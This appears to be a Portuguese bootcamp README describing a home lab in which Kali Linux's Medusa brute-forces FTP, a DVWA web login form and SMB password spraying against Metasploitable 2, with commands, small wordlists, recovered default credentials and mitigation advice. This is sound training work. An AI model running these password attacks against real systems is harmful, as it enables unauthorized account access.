# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> **Desafio de Projeto — Bootcamp Santander Cibersegurança do Zero à Prática (DIO)**
> Laboratório prático de ataque de força bruta com Kali Linux + Medusa contra o Metasploitable 2, e as medidas de proteção.

---

## 📌 Sobre este projeto

Neste repositório eu documento um laboratório prático de segurança ofensiva: montei um ambiente controlado com duas máquinas virtuais e executei um **ataque de força bruta real** contra um serviço vulnerável, usando a ferramenta **Medusa** no **Kali Linux**. O objetivo foi entender, na prática, como senhas fracas são quebradas e, principalmente, como se proteger desse tipo de ataque.

## 🎯 Objetivos de aprendizagem

- [x] Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- [x] Usar o Kali Linux e o Medusa em auditoria controlada
- [x] Reconhecer vulnerabilidades comuns e propor mitigação
- [x] Documentar um processo técnico de forma clara

## 🧪 Ambiente de laboratório

| Papel | Máquina | IP (rede host-only) |
|-------|---------|----------------------|
| 🗡️ Atacante | Kali Linux | `192.168.56.101` |
| 🎯 Alvo | Metasploitable 2 | `192.168.56.102` |

O **Metasploitable 2** é uma máquina virtual criada de propósito cheia de falhas de segurança, feita para servir de alvo em treinos e simulações — por isso ela **nunca** deve ficar exposta à internet. Para garantir isso, configurei a rede das duas VMs como **Host-Only** no VirtualBox, em vez de NAT.

Nesse modo, o Kali e o Metasploitable enxergam um ao outro numa **rede isolada** (`192.168.56.0/24`), mas ficam separados da internet. Isso importa por dois motivos:
- **Segurança:** ninguém de fora alcança a máquina vulnerável.
- **Legalidade:** o teste acontece só dentro do meu próprio laboratório, com autorização.

## 🧠 Conceito: força bruta e a ferramenta Medusa

Um ataque de **força bruta** é a tentativa de descobrir uma senha testando muitas possibilidades até acertar. Para isso se usa uma **wordlist** — uma lista de senhas candidatas. Há três abordagens principais:

- **Ataque de dicionário:** usa uma lista pronta de senhas comuns e já conhecidas.
- **Força bruta pura:** gera e testa combinações de caracteres, geralmente para senhas curtas.
- **Ataque híbrido:** parte de palavras comuns e aplica a lógica de como as pessoas criam senhas — trocando `a` por `@`, `o` por `0`, acrescentando nomes e anos.

Existem ainda variações mais estratégicas:

- **Password spraying:** testa **uma** senha comum (ex.: `admin123`) em **muitos** usuários diferentes, para não disparar o bloqueio por tentativas de um único login.
- **Credential stuffing:** usa pares de **login + senha que já vazaram** em outros sites, apostando que a pessoa reutilizou a mesma senha.

O **Medusa** é uma ferramenta do Kali Linux feita para esse tipo de teste: ela automatiza o envio de tentativas de login contra vários protocolos (FTP, SSH, SMB, formulários web…). O Kali já traz várias ferramentas assim pré-instaladas — **Hydra, Ncrack, John, WPScan, Patator** —, cada uma com seus pontos fortes.

**Anatomia de um comando Medusa:**

```bash
medusa -h <IP_ALVO> -u <usuario> -P <lista_de_senhas> -M <servico>
```

| Flag | Significado |
|------|-------------|
| `-h` | host alvo (IP) |
| `-u` / `-U` | um usuário / lista de usuários |
| `-p` / `-P` | uma senha / lista de senhas |
| `-M` | módulo (serviço: `ftp`, `http`, `smbnt`…) |
| `-t` | quantos logins testar em paralelo (threads) |
| `-f` | parar assim que achar a primeira senha válida |

## 🔓 Cenário 1 — Força bruta no FTP ✅ (executado)

**O que eu fiz:** ataquei o serviço **FTP** (porta 21) do Metasploitable. Criei uma pequena wordlist de senhas e rodei o Medusa apontando para o usuário `msfadmin` e essa lista, para ver a ferramenta descobrir a senha correta automaticamente.

**1. Wordlist criada (`senhas.txt`):**

```
123456
admin
root
toor
msfadmin
password
```

**2. Comando utilizado:**

```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas.txt -M ftp -t 6
```

- `-h 192.168.56.102` → IP do alvo (o Metasploitable).
- `-u msfadmin` → o usuário testado.
- `-P senhas.txt` → o arquivo com a lista de senhas (`-P` maiúsculo = arquivo).
- `-M ftp` → o serviço atacado (FTP).
- `-t 6` → testa 6 tentativas em paralelo, deixando o ataque mais rápido.

**3. Resultado obtido:**

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

✅ A senha `msfadmin` foi quebrada com sucesso.

![Ataque de força bruta no FTP com o Medusa encontrando a senha msfadmin](images/01-ftp-sucesso.webp)

**4. O que eu aprendi aqui:** a senha caiu quase instantaneamente porque `msfadmin` é uma senha **padrão e óbvia** (usuário e senha iguais, e de conhecimento público). Isso mostra na prática por que senhas de fábrica e senhas fracas são tão perigosas: qualquer lista básica as encontra em segundos. A lição é trocar a senha padrão por uma senha forte já na instalação de qualquer serviço.

## 🌐 Cenário 2 — Força bruta em formulário de login web (DVWA) ✅ (executado)

**O que eu fiz:** ataquei o formulário de login do **DVWA** (`/dvwa/login.php`), que roda no Metasploitable. Diferente do FTP, aqui a tentativa é enviada como uma **requisição HTTP POST**, então precisei informar ao Medusa a página, os campos do formulário e a mensagem de falha.

**1. Como descobri os parâmetros:** abri o DVWA no navegador, pressionei `F12` (DevTools) → aba **Network**, enviei um login qualquer e inspecionei a requisição **POST**. Os campos eram `username`, `password` e `Login`.

**2. Comando utilizado (módulo `http`):**

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

- `-M http` → módulo HTTP (formulário web)
- `-m PAGE:` → a página do login
- `-m FORM:` → os parâmetros do POST (`^USER^` e `^PASS^` são substituídos pelos valores das listas)
- `-m FAIL=` → o texto que aparece quando o login falha

**3. Resultado e uma lição importante (validação):** o Medusa retornou **vários** `[SUCCESS]`, porque o DVWA responde com um **redirecionamento (HTTP 302)** e o Medusa v2.3 tem dificuldade de distinguir sucesso de falha nessa situação (ele super-reporta, gerando falsos positivos). **Não confiei cegamente na ferramenta:** testei as credenciais manualmente e confirmei que a válida de verdade é:

```
Usuário: admin
Senha:   password
```

**4. O que eu aprendi aqui:** duas coisas. Primeira, **toda ferramenta tem limitações** — o módulo web do Medusa não lida bem com logins que redirecionam, o que pode gerar **falsos positivos**. Segunda, e mais importante: **sempre valide o resultado**. Um bom profissional confirma manualmente o que a ferramenta aponta, em vez de aceitar a saída automática como verdade.

![Medusa no formulário web do DVWA retornando vários sucessos — os falsos positivos causados pelo redirect HTTP 302](images/02-dvwa-web-login.png)

## 🗂️ Cenário 3 — Password spraying em SMB + enumeração ✅ (executado)

**O que eu fiz:** um **ataque em cadeia** contra o serviço SMB (Samba) do Metasploitable — primeiro enumerei os usuários, depois apliquei **password spraying** e, por fim, validei o acesso.

**Cenário simulado:** um atacante que, por engenharia social (phishing), desconfia que a rede usa senhas padrão fracas e as "pulveriza" em vários logins de uma vez — sem martelar um único usuário, o que evita bloqueios e chama menos atenção.

**1. Enumeração dos usuários (enum4linux):**

```bash
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

**2. Listas criadas:**

`smb_users.txt`:
```
user
msfadmin
service
```

`senhas_spray.txt` (senhas comuns/vazadas):
```
password
123456
Welcome123
msfadmin
```

**3. Password spraying (módulo `smbnt`):**

```bash
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

A lógica aqui é **muitos usuários (`-U`) × poucas senhas comuns (`-P`)** — o contrário da força bruta do Cenário 1.

**4. Resultado:**

```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

✅ Credencial encontrada: `msfadmin / msfadmin`, com acesso ao compartilhamento **ADMIN$**.

**5. Validação do acesso (smbclient):**

```bash
smbclient -L //192.168.56.102 -U msfadmin
```

A conexão listou os compartilhamentos (`tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`…), confirmando o acesso real.

**6. O que eu aprendi aqui:** o password spraying é mais **furtivo** que a força bruta, porque espalha o risco entre vários usuários em vez de atacar um só. E uma observação técnica que só deu pra ver comparando os cenários: aqui o Medusa deu um resultado **limpo** (só a credencial verdadeira foi marcada como sucesso), porque o **SMB devolve um sinal claro de sucesso/falha** — diferente do formulário web (Cenário 2), cujo redirect confundia a ferramenta. A lição central continua: **senhas padrão e fracas (usuário = senha) são o elo mais frágil.**

![Password spraying no SMB com o Medusa encontrando msfadmin e validação do acesso via smbclient](images/03-smb-spraying-sucesso.png)

## 🛡️ Medidas de proteção (mitigação)

Para se proteger de ataques de força bruta:

- **Senhas fortes e não óbvias:** longas, com letras, números e símbolos — e nunca iguais ao nome de usuário.
- **Bloqueio por tentativas:** travar a conta (ou aplicar atraso) após um número de tentativas erradas, inviabilizando testar milhares de senhas.
- **Autenticação multifator (MFA):** mesmo que a senha vaze, ainda falta o segundo fator.
- **Autenticação federada (OAuth 2.0 / SAML):** delega o login a um provedor de identidade confiável, que já tem proteções robustas contra esse tipo de ataque.
- **Reduzir a exposição:** não deixar serviços desnecessários abertos para a rede ou a internet.
- **Monitoramento:** acompanhar os logs de login para detectar muitas tentativas falhas.

## 📚 Reflexões e aprendizados

O que mais me marcou foi sair da teoria e ver o ataque funcionando de verdade: montar o laboratório, configurar a rede isolada, enumerar o alvo e ver o Medusa retornar o `SUCCESS`. Entendi que a segurança começa em coisas simples — uma senha forte e a troca das senhas padrão já barram a maioria desses ataques. Também reforcei a importância de fazer tudo em **ambiente controlado e autorizado**.

## 🔗 Referências

- Kali Linux — https://www.kali.org
- Medusa — documentação oficial (via Kali: https://www.kali.org/tools/medusa/)
- DVWA — Damn Vulnerable Web Application
- Metasploitable 2
- Nmap — https://nmap.org/book/man.html

---

> ⚠️ **Aviso ético:** todas as técnicas aqui descritas são para fins **educacionais**,
> em ambiente **controlado e autorizado** (laboratório próprio). Testar sistemas de
> terceiros sem permissão é crime.
